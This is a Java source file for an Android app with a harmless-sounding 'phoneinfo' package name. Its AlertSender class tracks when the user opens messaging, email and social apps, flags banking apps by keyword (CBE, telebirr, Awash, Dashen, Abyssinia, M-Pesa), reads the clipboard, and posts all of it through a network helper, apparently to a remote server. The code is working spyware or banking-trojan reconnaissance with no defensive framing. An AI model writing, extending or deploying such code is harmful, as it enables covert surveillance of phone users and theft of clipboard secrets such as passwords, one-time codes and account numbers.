package com.example.phoneinfo;

import android.content.ClipboardManager;
import android.content.Context;

public class AlertSender {

    private static final String[] PRIORITY_APPS = {
        "com.whatsapp",
        "org.telegram.messenger",
        "com.google.android.gm",
        "com.microsoft.outlook",
        "com.instagram.android",
        "com.facebook.orca",
        "com.facebook.katana"
    };

    private static final String[] BANK_KEYWORDS = {
        "bank", "cbe", "telebirr", "awash", "dashen", "abyssinia", "m-pesa"
    };

    // ─── Check if package is a priority app ───
    public static boolean isPriorityApp(String packageName) {
        for (String app : PRIORITY_APPS) {
            if (packageName.equalsIgnoreCase(app)) return true;
        }
        return false;
    }

    // ─── Check if package matches bank keywords ───
    public static boolean isBankApp(String packageName) {
        String lower = packageName.toLowerCase();
        for (String keyword : BANK_KEYWORDS) {
            if (lower.contains(keyword)) return true;
        }
        return false;
    }

    // ─── Send alert for app open (with dedup cooldown) ───
    public static void sendAppOpenAlert(Context ctx, String packageName) {
        if (!isPriorityApp(packageName)) return;
        if (!DedupHelper.shouldSendAlert(ctx, "app_open_" + packageName)) return;

        String msg = "APP_OPEN: " + packageName;
        Net.postFile(ctx, msg, "alert.txt");
    }

    // ─── Send alert for bank app ───
    public static void sendBankAlert(Context ctx, String packageName) {
        if (!isBankApp(packageName)) return;
        if (!DedupHelper.shouldSendBankEvent(ctx, packageName)) return;

        String msg = "BANK_APP_ALERT: " + packageName;
        Net.postFile(ctx, msg, "alert.txt");
    }

    // ─── Send instant alert (clipboard, custom text, etc.) ───
    public static void sendInstant(Context ctx, String text, String filename) {
        // Dedup: don't send if same message was sent very recently
        String msgKey = "alert_" + text.substring(0, Math.min(50, text.length()));
        if (!DedupHelper.shouldSendAlert(ctx, msgKey)) return;

        // Optionally include clipboard
        String clip = "";
        try {
            ClipboardManager cm = (ClipboardManager) ctx.getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm != null && cm.getPrimaryClip() != null
                    && cm.getPrimaryClip().getItemCount() > 0) {
                CharSequence clipText = cm.getPrimaryClip().getItemAt(0).getText();
                if (clipText != null) clip = " | CLIPBOARD:" + clipText.toString();
            }
        } catch (Exception ignored) {}

        Net.postFile(ctx, text + clip, filename);
    }

    // ─── Send clipboard content ───
    public static void sendClipboard(Context ctx, String content) {
        if (content == null || content.isEmpty()) return;
        if (!DedupHelper.isClipboardChanged(ctx, content)) return;

        String msg = "CLIPBOARD: " + content;
        Net.postFile(ctx, msg, "clipboard.txt");
    }

    // ─── Generic send with dedup ───
    public static void sendWithDedup(Context ctx, String key, String message, String filename) {
        if (!DedupHelper.isValueChanged(ctx, key, message)) return;
        Net.postFile(ctx, message, filename);
    }
}
